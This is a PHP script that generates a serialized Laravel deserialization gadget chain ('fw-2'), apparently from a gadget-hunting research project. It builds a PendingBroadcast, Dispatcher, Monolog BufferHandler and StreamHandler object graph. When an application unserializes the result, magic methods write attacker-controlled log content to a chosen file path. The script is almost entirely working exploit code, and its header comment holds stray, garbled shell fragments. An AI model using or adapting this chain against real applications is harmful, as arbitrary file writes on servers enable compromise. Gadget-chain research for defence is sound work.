<?php
/**
 * PHP deserialization-chain payload generator
 * project: laravel  chain: fw-2
 * chain: Strict gadget-chain test for fw-2 (FW). Uses only strict_unserialize.php; after unserialize() no application method is called - only PHP magic methods. set -u cd "$(dirname "$0")/../.." export PATH=/data/phpggc-hunt/bin:
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-2.php > payload.ser
 */

namespace Illuminate\Broadcasting {
#[\AllowDynamicProperties]
class PendingBroadcast {
    public $events;
    public $event;
}
}

namespace Illuminate\Events {
#[\AllowDynamicProperties]
class Dispatcher {
    public $container;
    public $listeners;
    public $wildcards;
    public $wildcardsCache;
    public $queueResolver;
    public $transactionManagerResolver;
    public $deferredEvents;
    public $deferringEvents;
    public $eventsToDefer;
}
}

namespace Illuminate\Container {
#[\AllowDynamicProperties]
class Container {
    public $resolved;
    public $bindings;
    public $methodBindings;
    public $instances;
    public $scopedInstances;
    public $aliases;
    public $abstractAliases;
    public $extenders;
    public $tags;
    public $buildStack;
    public $with;
    public $contextual;
    public $contextualAttributes;
    public $checkedForAttributeBindings;
    public $checkedForSingletonOrScopedAttributes;
    public $reboundCallbacks;
    public $globalBeforeResolvingCallbacks;
    public $globalResolvingCallbacks;
    public $globalAfterResolvingCallbacks;
    public $beforeResolvingCallbacks;
    public $resolvingCallbacks;
    public $afterResolvingCallbacks;
    public $afterResolvingAttributeCallbacks;
    public $environmentResolver;
}
}

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class BufferHandler {
    public $level;
    public $bubble;
    public $handler;
    public $bufferSize;
    public $bufferLimit;
    public $flushOnOverflow;
    public $buffer;
    public $initialized;
    public $processors;
}

#[\AllowDynamicProperties]
class StreamHandler {
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $inodeUrl;
}
}

namespace Monolog\Formatter {
#[\AllowDynamicProperties]
class LineFormatter {
    public $dateFormat;
    public $maxNormalizeDepth;
    public $maxNormalizeItemCount;
    public $maxTraceLength;
    public $jsonEncodeOptions;
    public $basePath;
    public $format;
    public $allowInlineLineBreaks;
    public $ignoreEmptyContextAndExtra;
    public $includeStacktraces;
    public $maxLevelNameLength;
    public $indentStacktraces;
    public $stacktracesParser;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class LogRecord {
    public $datetime;
    public $channel;
    public $level;
    public $message;
    public $context;
    public $extra;
    public $formatted;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug;
}
}

namespace Illuminate\Support {
#[\AllowDynamicProperties]
class Stringable {
    public $value;
}
}

namespace {
define('HUNT_ENUM_DEDUP', true);  // this chain: enums deduped by value (r:n)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laravel/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Illuminate\\Broadcasting\\PendingBroadcast'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00events", "\x00*\x00event"];
$v2 = (new \ReflectionClass('Illuminate\\Events\\Dispatcher'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00container", "\x00*\x00listeners", "\x00*\x00wildcards", "\x00*\x00wildcardsCache", "\x00*\x00queueResolver", "\x00*\x00transactionManagerResolver", "\x00*\x00deferredEvents", "\x00*\x00deferringEvents", "\x00*\x00eventsToDefer"];
$v3 = (new \ReflectionClass('Illuminate\\Container\\Container'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00resolved", "\x00*\x00bindings", "\x00*\x00methodBindings", "\x00*\x00instances", "\x00*\x00scopedInstances", "\x00*\x00aliases", "\x00*\x00abstractAliases", "\x00*\x00extenders", "\x00*\x00tags", "\x00*\x00buildStack", "\x00*\x00with", "contextual", "contextualAttributes", "\x00*\x00checkedForAttributeBindings", "\x00*\x00checkedForSingletonOrScopedAttributes", "\x00*\x00reboundCallbacks", "\x00*\x00globalBeforeResolvingCallbacks", "\x00*\x00globalResolvingCallbacks", "\x00*\x00globalAfterResolvingCallbacks", "\x00*\x00beforeResolvingCallbacks", "\x00*\x00resolvingCallbacks", "\x00*\x00afterResolvingCallbacks", "\x00*\x00afterResolvingAttributeCallbacks", "\x00*\x00environmentResolver"];
setp($v3, "resolved", []);
setp($v3, "bindings", []);
setp($v3, "methodBindings", []);
setp($v3, "instances", []);
setp($v3, "scopedInstances", []);
setp($v3, "aliases", []);
setp($v3, "abstractAliases", []);
setp($v3, "extenders", []);
setp($v3, "tags", []);
setp($v3, "buildStack", []);
setp($v3, "with", []);
setp($v3, "contextual", []);
setp($v3, "contextualAttributes", []);
setp($v3, "checkedForAttributeBindings", []);
setp($v3, "checkedForSingletonOrScopedAttributes", []);
setp($v3, "reboundCallbacks", []);
setp($v3, "globalBeforeResolvingCallbacks", []);
setp($v3, "globalResolvingCallbacks", []);
setp($v3, "globalAfterResolvingCallbacks", []);
setp($v3, "beforeResolvingCallbacks", []);
setp($v3, "resolvingCallbacks", []);
setp($v3, "afterResolvingCallbacks", []);
setp($v3, "afterResolvingAttributeCallbacks", []);
setp($v3, "environmentResolver", null);
setp($v2, "container", $v3);
$v31 = (new \ReflectionClass('Monolog\\Handler\\BufferHandler'))->newInstanceWithoutConstructor();
$v31->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00handler", "\x00*\x00bufferSize", "\x00*\x00bufferLimit", "\x00*\x00flushOnOverflow", "\x00*\x00buffer", "\x00*\x00initialized", "\x00*\x00processors"];
$v32 = enum_of(\Monolog\Level::Debug);
setp($v31, "level", $v32);
setp($v31, "bubble", true);
$v34 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter", "\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00Monolog\\Handler\\StreamHandler\x00inodeUrl"];
setp($v34, "level", $v32);
setp($v34, "bubble", true);
setp($v34, "processors", []);
$v38 = (new \ReflectionClass('Monolog\\Formatter\\LineFormatter'))->newInstanceWithoutConstructor();
$v38->__props = ["\x00*\x00dateFormat", "\x00*\x00maxNormalizeDepth", "\x00*\x00maxNormalizeItemCount", "\x00*\x00maxTraceLength", "\x00Monolog\\Formatter\\NormalizerFormatter\x00jsonEncodeOptions", "\x00*\x00basePath", "\x00*\x00format", "\x00*\x00allowInlineLineBreaks", "\x00*\x00ignoreEmptyContextAndExtra", "\x00*\x00includeStacktraces", "\x00*\x00maxLevelNameLength", "\x00*\x00indentStacktraces", "\x00*\x00stacktracesParser"];
setp($v38, "dateFormat", "Y-m-d\\TH:i:sP");
setp($v38, "maxNormalizeDepth", 9);
setp($v38, "maxNormalizeItemCount", 1000);
setp($v38, "maxTraceLength", null);
setp($v38, "jsonEncodeOptions", 2099008);
setp($v38, "basePath", "");
setp($v38, "format", "[%datetime%] %channel%.%level_name%: %message% %context% %extra%\x0A");
setp($v38, "allowInlineLineBreaks", false);
setp($v38, "ignoreEmptyContextAndExtra", false);
setp($v38, "includeStacktraces", false);
setp($v38, "maxLevelNameLength", null);
setp($v38, "indentStacktraces", "");
setp($v38, "stacktracesParser", null);
setp($v34, "formatter", $v38);
setp($v34, "streamChunkSize", 13421772);
setp($v34, "stream", null);
setp($v34, "url", "/data/phpggc-hunt/projects/laravel/exh/gen/../work/fw-2-proof.txt");
setp($v34, "errorMessage", null);
setp($v34, "filePermission", null);
setp($v34, "useLocking", false);
setp($v34, "fileOpenMode", "a");
setp($v34, "dirCreated", null);
setp($v34, "retrying", false);
setp($v34, "inodeUrl", 1995634284);
setp($v31, "handler", $v34);
setp($v31, "bufferSize", 1);
setp($v31, "bufferLimit", 0);
setp($v31, "flushOnOverflow", false);
$v66 = (new \ReflectionClass('Monolog\\LogRecord'))->newInstanceWithoutConstructor();
$v66->__props = ["datetime", "channel", "level", "message", "context", "extra", "formatted"];
$v67 = new DT("O:17:\"DateTimeImmutable\":3:{s:4:\"date\";s:26:\"2026-11-13 03:43:17.858153\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v66, "datetime", $v67);
setp($v66, "channel", "ch");
setp($v66, "level", enum_of(\Monolog\Level::Debug));
setp($v66, "message", "HUNT_FW_laravel_13_42_0_fw2 monolog fwrite via events listener");
setp($v66, "context", []);
setp($v66, "extra", []);
setp($v66, "formatted", null);
setp($v31, "buffer", [0 => $v66]);
setp($v31, "initialized", false);
setp($v31, "processors", []);
setp($v2, "listeners", ["Illuminate\\Support\\Stringable" => [0 => [0 => $v31, 1 => "close"]]]);
setp($v2, "wildcards", []);
setp($v2, "wildcardsCache", []);
setp($v2, "queueResolver", null);
setp($v2, "transactionManagerResolver", null);
setp($v2, "deferredEvents", []);
setp($v2, "deferringEvents", false);
setp($v2, "eventsToDefer", null);
setp($v1, "events", $v2);
$v87 = (new \ReflectionClass('Illuminate\\Support\\Stringable'))->newInstanceWithoutConstructor();
$v87->__props = ["\x00*\x00value"];
setp($v87, "value", "x");
setp($v1, "event", $v87);

echo hunt_ws($v1);
}
